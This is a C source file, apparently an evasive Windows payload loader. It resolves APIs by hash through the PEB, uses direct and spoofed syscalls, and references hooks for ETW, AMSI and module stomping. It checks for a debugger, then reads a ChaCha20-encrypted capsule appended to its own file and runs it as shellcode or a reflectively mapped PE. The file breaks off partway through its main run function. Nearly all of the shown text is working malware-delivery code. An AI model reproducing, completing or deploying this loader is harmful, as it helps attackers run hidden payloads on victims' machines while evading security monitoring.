#include <stddef.h>
#include <windows.h>
#include <intrin.h>

#include "chacha20.h"
#include "puff.h"
#include "syscalls.h"
#include "stomp.h"
#include "telemetry.h"
#ifdef indirect
#include "apt/indirect.h"
#endif
#ifdef preflight
#include "apt/preflight.h"
#endif
#ifdef vba
#include "apt/vba.h"
#endif
#ifdef launch
#include "apt/launch.h"
#endif
#include "apt/spoof.h"

#ifndef NT_SUCCESS
#define NT_SUCCESS(s) (((LONG)(s)) >= 0)
#endif

static size_t strlen_local(const char* s);

extern const unsigned int g_sleep_ms;
extern const unsigned int g_anti_analysis;

extern const unsigned int g_h_ntdll;
extern const unsigned int g_h_kernel32;
extern const unsigned int g_h_kernelbase;
extern const unsigned int g_h_ntclose;
extern const unsigned int g_h_ntdelayexecution;
extern const unsigned int g_h_ldrgetprocedureaddress;
extern const unsigned int g_h_virtualalloc;
extern const unsigned int g_h_virtualprotect;
extern const unsigned int g_h_loadlibrarya;
extern const unsigned int g_h_getprocaddress;
extern const unsigned int g_h_getmodulehandlea;
extern const unsigned int g_h_freelibrary;
extern const unsigned int g_h_getmodulefilenamea;
extern const unsigned int g_h_createfilea;
extern const unsigned int g_h_readfile;
extern const unsigned int g_h_setfilepointer;
extern const unsigned int g_h_ntallocatevirtualmemory;
extern const unsigned int g_h_ntprotectvirtualmemory;
extern const unsigned int g_h_ntcreatethreadex;
extern const unsigned int g_h_ntfreevirtualmemory;
extern const unsigned int g_h_ntcreatefile;
extern const unsigned int g_h_ntreadfile;
extern const unsigned int g_h_ntcreatesection;
extern const unsigned int g_h_ntmapviewofsection;
extern const unsigned int g_h_etweventwrite;
extern const unsigned int g_h_amsiscanbuffer;

#define capsule_version 1u
#define capsule_off_flags 4
#define capsule_off_orig 8
#define capsule_off_enlen 12
#define capsule_off_key 16
#define capsule_off_nonce 48
#define capsule_off_sha 60
#define capsule_header 92

#define hash_seed 0xA5B3C1D7u

typedef struct {
    USHORT Length;
    USHORT MaximumLength;
    PWSTR Buffer;
} unicode_string_t;

typedef unicode_string_t* PSS_UNICODE_STRING;

typedef struct {
    USHORT Length;
    USHORT MaximumLength;
    PCHAR Buffer;
} ansi_string_t;

typedef ansi_string_t* PSS_ANSI_STRING;

typedef struct {
    PVOID Flink;
    PVOID Blink;
} list_entry_t;

typedef struct {
    list_entry_t InLoadOrderLinks;
    list_entry_t InMemoryOrderLinks;
    list_entry_t InInitializationOrderLinks;
    PVOID DllBase;
    PVOID EntryPoint;
    ULONG SizeOfImage;
    unicode_string_t FullDllName;
    unicode_string_t BaseDllName;
} ldr_entry_t;

typedef struct {
    ULONG Length;
    BOOLEAN Initialized;
    PVOID SsHandle;
    list_entry_t InLoadOrderModuleList;
    list_entry_t InMemoryOrderModuleList;
    list_entry_t InInitializationOrderModuleList;
} peb_ldr_data_t;

typedef struct {
    BYTE InheritedAddressSpace;
    BYTE ReadImageFileExecOptions;
    BYTE BeingDebugged;
    BYTE BitField;
    PVOID Mutant;
    PVOID ImageBaseAddress;
    peb_ldr_data_t* Ldr;
} peb_t;

static unsigned int ss_rotr(unsigned int x, unsigned int n) {
    return (x >> n) | (x << (32 - n));
}

static unsigned int ss_hash_mix(unsigned int hash, unsigned int ch) {
    hash = ((hash << 5) + hash) ^ ch;
    return ss_rotr(hash, 13);
}

static unsigned int ss_hash_ascii_up(const char* s) {
    unsigned int h = hash_seed;
    const unsigned char* p = (const unsigned char*)s;
    while (*p) {
        unsigned int c = *p;
        if (c >= 'a' && c <= 'z')
            c -= 0x20;
        h = ss_hash_mix(h, c);
        p++;
    }
    return h;
}

static unsigned int ss_hash_wide_up(unicode_string_t us) {
    unsigned int h = hash_seed;
    unsigned int n = us.Length / sizeof(WCHAR);
    unsigned int i;
    for (i = 0; i < n; i++) {
        unsigned int c = (unsigned int)us.Buffer[i];
        if (c >= 'a' && c <= 'z')
            c -= 0x20;
        h = ss_hash_mix(h, c);
    }
    return h;
}

static peb_t* ss_peb(void) {
    unsigned long long p;

    asm("movq %%gs:0x60, %0" : "=r"(p));
    return (peb_t*)p;
}

PVOID ss_find_module(ctx_t* ctx, unsigned int namehash) {
    peb_t* peb = ss_peb();
    list_entry_t* head;
    list_entry_t* ent;
    if (!peb || !peb->Ldr)
        return 0;
    head = &peb->Ldr->InLoadOrderModuleList;
    ent = head->Flink;
    while (ent != head) {
        ldr_entry_t* ldr = (ldr_entry_t*)ent;
        if (ss_hash_wide_up(ldr->BaseDllName) == namehash)
            return ldr->DllBase;
        ent = ent->Flink;
    }
    (void)ctx;
    return 0;
}

#if defined(stomp) || defined(telemetry)

int ss_system32(ctx_t* ctx, WCHAR* out, int outchars) {
    peb_t* peb = ss_peb();
    list_entry_t* head;
    list_entry_t* ent;
    (void)ctx;
    if (!peb || !peb->Ldr)
        return 0;
    head = &peb->Ldr->InLoadOrderModuleList;
    ent = head->Flink;
    while (ent != head) {
        ldr_entry_t* ldr = (ldr_entry_t*)ent;
        if (ss_hash_wide_up(ldr->BaseDllName) == g_h_ntdll) {
            USHORT n;
            int i;
            int cut = -1;
            if (!ldr->FullDllName.Buffer)
                return 0;
            n = ldr->FullDllName.Length;
            if (!n || (n % sizeof(WCHAR)) || n / sizeof(WCHAR) > 512)
                return 0;
            n = (USHORT)(n / sizeof(WCHAR));
            for (i = 0; i < (int)n; i++)
                if (ldr->FullDllName.Buffer[i] == L'\\')
                    cut = i;
            if (cut < 0 || cut + 2 > outchars)
                return 0;
            for (i = 0; i <= cut; i++)
                out[i] = ldr->FullDllName.Buffer[i];
            out[cut + 1] = 0;
            return 1;
        }
        ent = ent->Flink;
    }
    return 0;
}
#endif

static int ss_stricmp_ascii(const char* a, const char* b) {
    while (*a && *b) {
        char ca = *a, cb = *b;
        if (ca >= 'a' && ca <= 'z') ca = (char)(ca - 32);
        if (cb >= 'a' && cb <= 'z') cb = (char)(cb - 32);
        if (ca != cb)
            return 0;
        a++;
        b++;
    }
    return *a == *b;
}

static const char* ss_strchr_ascii(const char* s, char c) {
    while (*s) {
        if (*s == c)
            return s;
        s++;
    }
    return 0;
}

static int ss_strncpy_mod(char* dst, const char* src, int n) {
    int i = 0;
    while (i < n - 1 && src[i] && src[i] != '.') {
        dst[i] = src[i];
        i++;
    }
    dst[i] = 0;
    return i;
}

static unsigned int ss_le32(const unsigned char* p) {
    return (unsigned int)p[0] | ((unsigned int)p[1] << 8) | ((unsigned int)p[2] << 16) | ((unsigned int)p[3] << 24);
}

static int ss_bytes_eq(const unsigned char* a, const unsigned char* b, size_t n) {
    size_t i;
    for (i = 0; i < n; i++)
        if (a[i] != b[i])
            return 0;
    return 1;
}

static void ss_memcpy(unsigned char* d, const unsigned char* s, size_t n) {
    while (n--)
        *d++ = *s++;
}

static void ss_scrub(void* p, size_t n) {
    unsigned char* c = (unsigned char*)p;
    while (n--)
        *c++ = 0;
}

static unsigned long long ss_seed;

static unsigned long long ss_xr(void) {
    ss_seed ^= ss_seed << 13;
    ss_seed ^= ss_seed >> 7;
    ss_seed ^= ss_seed << 17;
    return ss_seed;
}

static void ss_delay(ctx_t* ctx, unsigned int ms) {
    LARGE_INTEGER t;
    if (!ctx->NtDelayExecution)
        return;
    t.QuadPart = -(LONGLONG)ms * 10000;
    ctx->NtDelayExecution(FALSE, &t);
}

static size_t strlen_local(const char* s) {
    size_t n = 0;
    while (s[n])
        n++;
    return n;
}

static PVOID ss_resolve_forward(ctx_t* ctx, const char* fwd) {
    const char* dot = ss_strchr_ascii(fwd, '.');
    char mod[128];
    ansi_string_t fs;
    PVOID out = 0;
    HMODULE m;
    if (!dot || !ctx->LdrGetProcedureAddress || !ctx->GetModuleHandleA)
        return 0;
    ss_strncpy_mod(mod, fwd, (int)sizeof(mod));
    m = ctx->GetModuleHandleA(mod);
    if (!m && ctx->LoadLibraryA)
        m = ctx->LoadLibraryA(mod);
    if (!m)
        return 0;
    if (dot[1] == '#') {
        ULONG ord = 0;
        const char* o = dot + 2;
        while (*o >= '0' && *o <= '9')
            ord = ord * 10 + (unsigned int)(*o++ - '0');
        if (NT_SUCCESS(ctx->LdrGetProcedureAddress(m, 0, ord, &out)))
            return out;
        return 0;
    }
    fs.Buffer = (PCHAR)(dot + 1);
    fs.Length = (USHORT)strlen_local(dot + 1);
    fs.MaximumLength = (USHORT)(fs.Length + 1);
    if (NT_SUCCESS(ctx->LdrGetProcedureAddress(m, &fs, 0, &out)))
        return out;
    return 0;
}

PVOID ss_export_by_hash(ctx_t* ctx, PVOID base, unsigned int fhash) {
    IMAGE_DOS_HEADER* dos;
    IMAGE_NT_HEADERS* nt;
    IMAGE_DATA_DIRECTORY* expdd;
    IMAGE_EXPORT_DIRECTORY* exp;
    unsigned long* names;
    unsigned long* funcs;
    unsigned short* ords;
    unsigned int i;
    if (!base || !fhash)
        return 0;
    dos = (IMAGE_DOS_HEADER*)base;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE)
        return 0;
    nt = (IMAGE_NT_HEADERS*)((unsigned char*)base + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE)
        return 0;
    expdd = &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    if (!expdd->VirtualAddress || !expdd->Size)
        return 0;
    exp = (IMAGE_EXPORT_DIRECTORY*)((unsigned char*)base + expdd->VirtualAddress);
    names = (unsigned long*)((unsigned char*)base + exp->AddressOfNames);
    funcs = (unsigned long*)((unsigned char*)base + exp->AddressOfFunctions);
    ords = (unsigned short*)((unsigned char*)base + exp->AddressOfNameOrdinals);
    for (i = 0; i < exp->NumberOfNames; i++) {
        const char* fn = (const char*)base + names[i];
        unsigned long rva;
        if (ss_hash_ascii_up(fn) != fhash)
            continue;
        rva = funcs[ords[i]];
        if (rva >= expdd->VirtualAddress && rva < expdd->VirtualAddress + expdd->Size)
            return ss_resolve_forward(ctx, (const char*)base + rva);
        return (PVOID)((unsigned char*)base + rva);
    }
    return 0;
}

static PVOID ss_get_func(ctx_t* ctx, unsigned int fhash) {
    unsigned int mods[3];
    int i;
    mods[0] = g_h_kernelbase;
    mods[1] = g_h_kernel32;
    mods[2] = g_h_ntdll;
    for (i = 0; i < 3; i++) {
        PVOID m = ss_find_module(ctx, mods[i]);
        if (!m)
            continue;
        {
            PVOID f = ss_export_by_hash(ctx, m, fhash);
            if (f)
                return f;
        }
    }
    (void)ctx;
    return 0;
}

#ifdef dbg_on
static const char trace_path[] = "C:\\Users\\labadmin\\Desktop\\sl_trace.txt";

static void dbg_impl(const char* msg) {
    HANDLE h;
    DWORD w;
    h = CreateFileA(trace_path, 0x0004, 0, 0, 4, 0x80, 0);
    if (h == (HANDLE)(-1))
        return;
    WriteFile(h, msg, (DWORD)strlen_local(msg), &w, 0);
    WriteFile(h, "\r\n", 2, &w, 0);
    CloseHandle(h);
}

static const char hex_digits[] = "0123456789abcdef";

static void dbgh_impl(const char* tag, const unsigned char* b, int n) {
    char out[160];
    int i = 0;
    int j;
    while (*tag && i < 100)
        out[i++] = *tag++;
    out[i++] = ':';
    if (n > 24)
        n = 24;
    for (j = 0; j < n && i < 150; j++) {
        out[i++] = hex_digits[b[j] >> 4];
        out[i++] = hex_digits[b[j] & 15];
    }
    out[i] = 0;
    dbg_impl(out);
}

void ss_dbg(const char* msg) { dbg_impl(msg); }

#define dbg(m) dbg_impl(m)
#define dbgh(t, b, n) dbgh_impl(t, b, n)
#else
#define dbg(m) ((void)0)
#define dbgh(t, b, n) ((void)0)
#endif

static int ss_init_ctx(ctx_t* ctx) {
    ctx->ntdll = ss_find_module(ctx, g_h_ntdll);
    ctx->kernel32 = ss_find_module(ctx, g_h_kernel32);
    ctx->kernelbase = ss_find_module(ctx, g_h_kernelbase);
    ctx->LdrGetProcedureAddress = (ldrgetprocedureaddress_t)ss_get_func(ctx, g_h_ldrgetprocedureaddress);
    ctx->NtDelayExecution = (ntdelayexecution_t)ss_get_func(ctx, g_h_ntdelayexecution);
    ctx->NtClose = (ntclose_t)ss_get_func(ctx, g_h_ntclose);
    ctx->VirtualAlloc = (virtualalloc_t)ss_get_func(ctx, g_h_virtualalloc);
    ctx->VirtualProtect = (virtualprotect_t)ss_get_func(ctx, g_h_virtualprotect);
    ctx->LoadLibraryA = (loadlibrarya_t)ss_get_func(ctx, g_h_loadlibrarya);
    ctx->GetProcAddress = (getprocaddress_t)ss_get_func(ctx, g_h_getprocaddress);
    ctx->GetModuleHandleA = (getmodulehandlea_t)ss_get_func(ctx, g_h_getmodulehandlea);
    ctx->FreeLibrary = (freelibrary_t)ss_get_func(ctx, g_h_freelibrary);
    ctx->GetModuleFileNameA = (getmodulefilenamea_t)ss_get_func(ctx, g_h_getmodulefilenamea);
    ctx->CreateFileA = (createfilea_t)ss_get_func(ctx, g_h_createfilea);
    ctx->ReadFile = (readfile_t)ss_get_func(ctx, g_h_readfile);
    ctx->SetFilePointer = (setfilepointer_t)ss_get_func(ctx, g_h_setfilepointer);
    ss_resolve_ssns(ctx);
#ifdef indirect

    ss_indirect_install(ctx);
#endif
#ifdef stackspoof

    ss_spoof_init(ctx);
#endif

    return ctx->VirtualAlloc && ctx->VirtualProtect &&
           ssn_NtAllocateVirtualMemory && ssn_NtProtectVirtualMemory;
}

typedef struct {
    unsigned int state[8];
    unsigned long long length;
    unsigned char block[64];
    unsigned int block_used;
} sha_t;

static const unsigned int sha_k[64] = {
    0x428a2f98u, 0x71374491u, 0xb5c0fbcfu, 0xe9b5dba5u, 0x3956c25bu, 0x59f111f1u, 0x923f82a4u, 0xab1c5ed5u,
    0xd807aa98u, 0x12835b01u, 0x243185beu, 0x550c7dc3u, 0x72be5d74u, 0x80deb1feu, 0x9bdc06a7u, 0xc19bf174u,
    0xe49b69c1u, 0xefbe4786u, 0x0fc19dc6u, 0x240ca1ccu, 0x2de92c6fu, 0x4a7484aau, 0x5cb0a9dcu, 0x76f988dau,
    0x983e5152u, 0xa831c66du, 0xb00327c8u, 0xbf597fc7u, 0xc6e00bf3u, 0xd5a79147u, 0x06ca6351u, 0x14292967u,
    0x27b70a85u, 0x2e1b2138u, 0x4d2c6dfcu, 0x53380d13u, 0x650a7354u, 0x766a0abbu, 0x81c2c92eu, 0x92722c85u,
    0xa2bfe8a1u, 0xa81a664bu, 0xc24b8b70u, 0xc76c51a3u, 0xd192e819u, 0xd6990624u, 0xf40e3585u, 0x106aa070u,
    0x19a4c116u, 0x1e376c08u, 0x2748774cu, 0x34b0bcb5u, 0x391c0cb3u, 0x4ed8aa4au, 0x5b9cca4fu, 0x682e6ff3u,
    0x748f82eeu, 0x78a5636fu, 0x84c87814u, 0x8cc70208u, 0x90befffau, 0xa4506cebu, 0xbef9a3f7u, 0xc67178f2u};

static void ss_sha_block(sha_t* c, const unsigned char* p) {
    unsigned int w[64];
    unsigned int a, b, cc, d, e, f, g, h;
    int i;
    for (i = 0; i < 16; i++)
        w[i] = ((unsigned int)p[i * 4] << 24) | ((unsigned int)p[i * 4 + 1] << 16) |
               ((unsigned int)p[i * 4 + 2] << 8) | (unsigned int)p[i * 4 + 3];
    for (i = 16; i < 64; i++) {
        unsigned int s0 = ss_rotr(w[i - 15], 7) ^ ss_rotr(w[i - 15], 18) ^ (w[i - 15] >> 3);
        unsigned int s1 = ss_rotr(w[i - 2], 17) ^ ss_rotr(w[i - 2], 19) ^ (w[i - 2] >> 10);
        w[i] = w[i - 16] + s0 + w[i - 7] + s1;
    }
    a = c->state[0]; b = c->state[1]; cc = c->state[2]; d = c->state[3];
    e = c->state[4]; f = c->state[5]; g = c->state[6]; h = c->state[7];
    for (i = 0; i < 64; i++) {
        unsigned int S1 = ss_rotr(e, 6) ^ ss_rotr(e, 11) ^ ss_rotr(e, 25);
        unsigned int ch = (e & f) ^ (~e & g);
        unsigned int t1 = h + S1 + ch + sha_k[i] + w[i];
        unsigned int S0 = ss_rotr(a, 2) ^ ss_rotr(a, 13) ^ ss_rotr(a, 22);
        unsigned int maj = (a & b) ^ (a & cc) ^ (b & cc);
        unsigned int t2 = S0 + maj;
        h = g; g = f; f = e; e = d + t1;
        d = cc; cc = b; b = a; a = t1 + t2;
    }
    c->state[0] += a; c->state[1] += b; c->state[2] += cc; c->state[3] += d;
    c->state[4] += e; c->state[5] += f; c->state[6] += g; c->state[7] += h;
}

static void ss_sha_init(sha_t* c) {
    c->state[0] = 0x6a09e667u; c->state[1] = 0xbb67ae85u;
    c->state[2] = 0x3c6ef372u; c->state[3] = 0xa54ff53au;
    c->state[4] = 0x510e527fu; c->state[5] = 0x9b05688cu;
    c->state[6] = 0x1f83d9abu; c->state[7] = 0x5be0cd19u;
    c->length = 0;
    c->block_used = 0;
}

static void ss_sha_update(sha_t* c, const unsigned char* data, unsigned long long len) {
    unsigned int take;
    c->length += len;
    while (len) {
        take = (unsigned int)(64 - c->block_used);
        if (take > len)
            take = (unsigned int)len;
        while (take) {
            c->block[c->block_used] = *data++;
            c->block_used++;
            take--;
            len--;
        }
        if (c->block_used == 64) {
            ss_sha_block(c, c->block);
            c->block_used = 0;
        }
    }
}

static void ss_sha_final(sha_t* c, unsigned char out[32]) {
    unsigned long long total = c->length * 8ULL;
    unsigned char pad = 0x80;
    unsigned char zero = 0;
    unsigned char lenb[8];
    int i;
    ss_sha_update(c, &pad, 1);
    while (c->block_used != 56)
        ss_sha_update(c, &zero, 1);
    for (i = 0; i < 8; i++)
        lenb[i] = (unsigned char)(total >> (56 - 8 * i));
    ss_sha_update(c, lenb, 8);
    for (i = 0; i < 8; i++) {
        out[i * 4] = (unsigned char)(c->state[i] >> 24);
        out[i * 4 + 1] = (unsigned char)(c->state[i] >> 16);
        out[i * 4 + 2] = (unsigned char)(c->state[i] >> 8);
        out[i * 4 + 3] = (unsigned char)(c->state[i]);
    }
}

static int ss_is_pe(const unsigned char* p, size_t n) {
    IMAGE_DOS_HEADER* dos;
    IMAGE_NT_HEADERS* nt;
    unsigned int e_lfanew;
    if (n < 0x40)
        return 0;
    if (p[0] != 'M' || p[1] != 'Z')
        return 0;
    e_lfanew = (unsigned int)((const IMAGE_DOS_HEADER*)p)->e_lfanew;
    if (e_lfanew < 0x40 || e_lfanew + 0x108 > (unsigned int)n)
        return 0;
    dos = (IMAGE_DOS_HEADER*)p;
    nt = (IMAGE_NT_HEADERS*)(p + dos->e_lfanew);
    return nt->Signature == IMAGE_NT_SIGNATURE;
}

static void* ss_alloc(ctx_t* ctx, size_t size, unsigned long protect) {
    void* base = 0;
    unsigned long long sz = (unsigned long long)size;
    LONG st;
    (void)ctx;
    if (!ssn_NtAllocateVirtualMemory)
        return 0;
    if (ss_spoof_available())
        st = spoofed(NtAllocateVirtualMemory, (HANDLE)-1, &base, 0, &sz,
                        MEM_RESERVE | MEM_COMMIT, protect);
    else
        st = sl_NtAllocateVirtualMemory((HANDLE)-1, &base, 0, &sz,
                                        MEM_RESERVE | MEM_COMMIT, protect);
    if (!NT_SUCCESS(st))
        return 0;
    return base;
}

static int ss_protect(ctx_t* ctx, void* addr, size_t size, unsigned long newprot) {
    void* base = addr;
    unsigned long long sz = (unsigned long long)size;
    unsigned long old = 0;
    LONG st;
    (void)ctx;
    if (!ssn_NtProtectVirtualMemory)
        return 0;
    if (ss_spoof_available())
        st = spoofed(NtProtectVirtualMemory, (HANDLE)-1, &base, &sz, newprot, &old);
    else
        st = sl_NtProtectVirtualMemory((HANDLE)-1, &base, &sz, newprot, &old);
    return NT_SUCCESS(st) ? 1 : 0;
}

void ss_scrub_free(ctx_t* ctx, void* base, size_t size) {
    void* b = base;
    SIZE_T s = 0;
    (void)ctx;
    if (!base || !size)
        return;
    ss_scrub(base, size);
    if (!ssn_NtFreeVirtualMemory)
        return;
    sl_NtFreeVirtualMemory((HANDLE)-1, &b, &s, 0x8000 );
}

static void ss_map_pe(ctx_t* ctx, const unsigned char* data, size_t size) {
    IMAGE_DOS_HEADER* dos = (IMAGE_DOS_HEADER*)data;
    IMAGE_NT_HEADERS* nt = (IMAGE_NT_HEADERS*)(data + dos->e_lfanew);
    IMAGE_SECTION_HEADER* sec;
    unsigned char* base;
    unsigned char* ep;
    WORD i;
    size_t imgsize = nt->OptionalHeader.SizeOfImage;

    base = (unsigned char*)ss_alloc(ctx, imgsize, PAGE_READWRITE);
    if (!base)
        return;
    dbg("map_enter");
    sec = (IMAGE_SECTION_HEADER*)((unsigned char*)&nt->OptionalHeader + nt->FileHeader.SizeOfOptionalHeader);
    for (i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        size_t copy = sec[i].SizeOfRawData;
        DWORD prot = PAGE_READONLY;
        if (copy && (size_t)sec[i].PointerToRawData + copy > size)
            copy = (sec[i].PointerToRawData < size) ? (size - (size_t)sec[i].PointerToRawData) : 0;
        if (copy)
            ss_memcpy(base + sec[i].VirtualAddress, data + sec[i].PointerToRawData, copy);
        if (sec[i].Characteristics & IMAGE_SCN_MEM_WRITE)
            prot = (sec[i].Characteristics & IMAGE_SCN_MEM_EXECUTE) ? PAGE_EXECUTE_READWRITE : PAGE_READWRITE;
        else if (sec[i].Characteristics & IMAGE_SCN_MEM_EXECUTE)
            prot = PAGE_EXECUTE_READ;
        (void)prot;
    }

    if ((uintptr_t)base != (uintptr_t)nt->OptionalHeader.ImageBase) {
        IMAGE_DATA_DIRECTORY* rl = &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC];
        if (rl->VirtualAddress && rl->Size) {
                unsigned long long delta = (unsigned long long)(uintptr_t)base - (unsigned long long)nt->OptionalHeader.ImageBase;
                unsigned char* rb = base + rl->VirtualAddress;
            unsigned long done = 0;
            while (done < rl->Size) {
                IMAGE_BASE_RELOCATION* blk = (IMAGE_BASE_RELOCATION*)(rb + done);
                unsigned long cnt;
                unsigned long k;
                if (!blk->SizeOfBlock)
                    break;
                cnt = (blk->SizeOfBlock - sizeof(IMAGE_BASE_RELOCATION)) / sizeof(WORD);
                for (k = 0; k < cnt; k++) {
                    WORD e = ((WORD*)(rb + done + sizeof(IMAGE_BASE_RELOCATION)))[k];
                    unsigned int type = e >> 12;
                    unsigned char* spot = base + blk->VirtualAddress + (e & 0xFFF);
                    if (type == IMAGE_REL_BASED_ABSOLUTE)
                        continue;
                    if (type == IMAGE_REL_BASED_HIGHLOW) {
                        *(unsigned int*)spot += (unsigned int)delta;
                    } else if (type == IMAGE_REL_BASED_DIR64) {
                        *(unsigned long long*)spot += delta;
                    }
                }
                done += blk->SizeOfBlock;
            }
        }
    }

    {
        IMAGE_DATA_DIRECTORY* imp = &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT];
        dbg("map_reloc");
        dbgh("imp_va", (unsigned char*)&imp->VirtualAddress, 8);
        if (imp->VirtualAddress && imp->Size) {
            IMAGE_IMPORT_DESCRIPTOR* d = (IMAGE_IMPORT_DESCRIPTOR*)(base + imp->VirtualAddress);
            for (; d->Name; d++) {
                const char* nm = (const char*)base + d->Name;
                HMODULE m = ctx->GetModuleHandleA(nm);
                unsigned long long* thunk;
                unsigned long long* orig;
                int k;
                if (!m)
                    m = ctx->LoadLibraryA(nm);
                dbgh("imp_mod", (unsigned char*)&m, 8);
                if (!m)
                    continue;
                thunk = (unsigned long long*)(base + d->FirstThunk);
                orig = d->OriginalFirstThunk ? (unsigned long long*)(base + d->OriginalFirstThunk)
                                             : (unsigned long long*)(base + d->FirstThunk);
                for (k = 0; orig[k]; k++) {
                    if (orig[k] & (1ull << 63))
                        thunk[k] = (unsigned long long)(uintptr_t)ctx->GetProcAddress(m, (LPCSTR)(uintptr_t)(orig[k] & 0xFFFF));
                    else
                        thunk[k] = (unsigned long long)(uintptr_t)ctx->GetProcAddress(m, (const char*)base + (unsigned int)(orig[k] & 0xFFFFFFFF) + 2);
                    dbgh("imp_fn", (unsigned char*)&thunk[k], 8);
                }
            }
        }
    }

    dbg("map_imports");
    for (i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        size_t copy = sec[i].Misc.VirtualSize ? sec[i].Misc.VirtualSize : sec[i].SizeOfRawData;
        DWORD prot = PAGE_READONLY;
        if (!copy)
            continue;
        if (sec[i].Characteristics & IMAGE_SCN_MEM_WRITE)
            prot = (sec[i].Characteristics & IMAGE_SCN_MEM_EXECUTE) ? PAGE_EXECUTE_READWRITE : PAGE_READWRITE;
        else if (sec[i].Characteristics & IMAGE_SCN_MEM_EXECUTE)
            prot = PAGE_EXECUTE_READ;
        ss_protect(ctx, base + sec[i].VirtualAddress, copy, prot);
    }

    dbg("map_prot");
    {
        IMAGE_DATA_DIRECTORY* tlsd = &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_TLS];
        if (tlsd->VirtualAddress && tlsd->Size) {
            IMAGE_TLS_DIRECTORY* tls = (IMAGE_TLS_DIRECTORY*)(base + tlsd->VirtualAddress);
            if (tls->StartAddressOfRawData && tls->EndAddressOfRawData) {
                unsigned long long* p = (unsigned long long*)(uintptr_t)tls->StartAddressOfRawData;
                unsigned long long* e = (unsigned long long*)(uintptr_t)tls->EndAddressOfRawData;
                void* tmem = (void*)(base + tlsd->VirtualAddress);
                for (; p < e; p++) {
                    if (*p)
                        ((PIMAGE_TLS_CALLBACK)(uintptr_t)*p)(tmem, DLL_PROCESS_ATTACH, 0);
                }
            }
        }
    }

    ep = base + nt->OptionalHeader.AddressOfEntryPoint;
    dbg("map_call");
    if (nt->FileHeader.Characteristics & IMAGE_FILE_DLL) {
        dbg("map_dll_entry");
        ((BOOL(WINAPI*)(HMODULE, DWORD, LPVOID))(uintptr_t)ep)((HMODULE)base, DLL_PROCESS_ATTACH, 0);
    } else {
        ((int (*)(void))(uintptr_t)ep)();
    }
    dbg("map_done");
}

static unsigned char* ss_load_overlay_capsule(ctx_t* ctx, size_t* out_size) {
    char path[1024];
    unsigned char trailer[16];
    unsigned char* buf;
    unsigned long long fsize, clen, start, total;
    LONG hi;
    DWORD lo, got, want;
    HANDLE hf;
    *out_size = 0;
    if (!ctx->GetModuleFileNameA || !ctx->CreateFileA || !ctx->ReadFile || !ctx->SetFilePointer)
        return 0;
    if (!ctx->self)
        return 0;
    if (!ctx->GetModuleFileNameA((HMODULE)ctx->self, path, (DWORD)sizeof(path)))
        return 0;
    hf = ctx->CreateFileA(path, 0x80000000u, 0x00000007u, 0, 3u, 0x80u, 0);
    if (hf == (HANDLE)(-1))
        return 0;
    hi = 0;
    lo = ctx->SetFilePointer(hf, 0, &hi, 2u);
    fsize = ((unsigned long long)(unsigned long)hi << 32) | (unsigned long long)lo;
    if (fsize < 16ull + capsule_header + 4) {
        if (ctx->NtClose) ctx->NtClose(hf);
        return 0;
    }
    hi = (LONG)((fsize - 16ull) >> 32);
    ctx->SetFilePointer(hf, (DWORD)(fsize - 16ull), &hi, 0u);
    got = 0;
    if (!ctx->ReadFile(hf, trailer, 16, &got, 0) || got != 16) {
        if (ctx->NtClose) ctx->NtClose(hf);
        return 0;
    }
    clen = (unsigned long long)ss_le32(trailer) | ((unsigned long long)ss_le32(trailer + 4) << 32);
    if (ss_le32(trailer + 8) != 0x4C534C53u || ss_le32(trailer + 12) != 1u) {
        if (ctx->NtClose) ctx->NtClose(hf);
        return 0;
    }
    if (clen < (unsigned long long)(capsule_header + 4) || clen > 0x04000000ull || clen + 16ull > fsize) {
        if (ctx->NtClose) ctx->NtClose(hf);
        return 0;
    }
    start = fsize - 16ull - clen;
    hi = (LONG)(start >> 32);
    ctx->SetFilePointer(hf, (DWORD)start, &hi, 0u);
    buf = (unsigned char*)ss_alloc(ctx, (size_t)clen, PAGE_READWRITE);
    if (!buf) {
        if (ctx->NtClose) ctx->NtClose(hf);
        return 0;
    }
    total = 0;
    while (total < clen) {
        want = (DWORD)((clen - total) > 0x00040000ull ? 0x00040000ull : (clen - total));
        got = 0;
        if (!ctx->ReadFile(hf, buf + total, want, &got, 0) || !got)
            break;
        total += got;
    }
    if (ctx->NtClose) ctx->NtClose(hf);
    if (total != clen) {
        ss_scrub_free(ctx, buf, (size_t)clen);
        return 0;
    }
    dbg("overlay_ok");
    *out_size = (size_t)clen;
    return buf;
}

typedef struct {
    ctx_t* ctx;
    unsigned char* region;
    size_t len;
} exec_arg_t;

static exec_arg_t ss_exec_arg;

static void ss_exec_region(void* v) {
    exec_arg_t* a = (exec_arg_t*)v;
    ctx_t* ctx = a->ctx;
    unsigned char* plain = a->region;
    size_t plainlen = a->len;
#ifdef stomp
    int sr;

    sr = ss_stomp_run(ctx, plain, plainlen);
    if (sr == 2)
        return;
#endif

#ifdef vba

    ss_vba_init(ctx, plain, (unsigned long long)plainlen);
#endif
    if (ss_protect(ctx, plain, plainlen, PAGE_EXECUTE_READ)) {
        ((void (*)(void))(uintptr_t)plain)();
        ss_protect(ctx, plain, plainlen, PAGE_READWRITE);
#ifdef vba

        ss_vba_detach();
#endif
    }
    ss_scrub_free(ctx, plain, plainlen);
}

static void ss_run(ctx_t* ctx) {
    unsigned char* cap;
    size_t capsize;
    unsigned int flags, orig, enclen;
    const unsigned char *key, *nonce, *sha, *ct;
    unsigned char* blob;
    unsigned char* out = 0;
    unsigned char* plain;
    size_t plainlen;
    unsigned char digest[32];
    sha_t s;

    ss_delay(ctx, g_sleep_ms + (unsigned int)(ss_xr() % 500u));

    if (g_anti_analysis) {
        peb_t* peb = ss_peb();
        int susp = peb && peb->BeingDebugged;
        if (susp) {
            if (g_anti_analysis == 2)
                return;
            ss_delay(ctx, 4000u + (unsigned int)(ss_xr() % 4000u));
        }
    }

    cap = ss_load_overlay_capsule(ctx, &capsize);
    if (!cap)
        return;

    if (capsize < capsule_header + 4) {
        ss_scrub_free(ctx, cap, capsize);
        return;
    }
    if (ss_le32(cap) != capsule_version) {
        ss_scrub_free(ctx, cap, capsize);
        return;
    }
    flags = ss_le32(cap + capsule_off_flags);
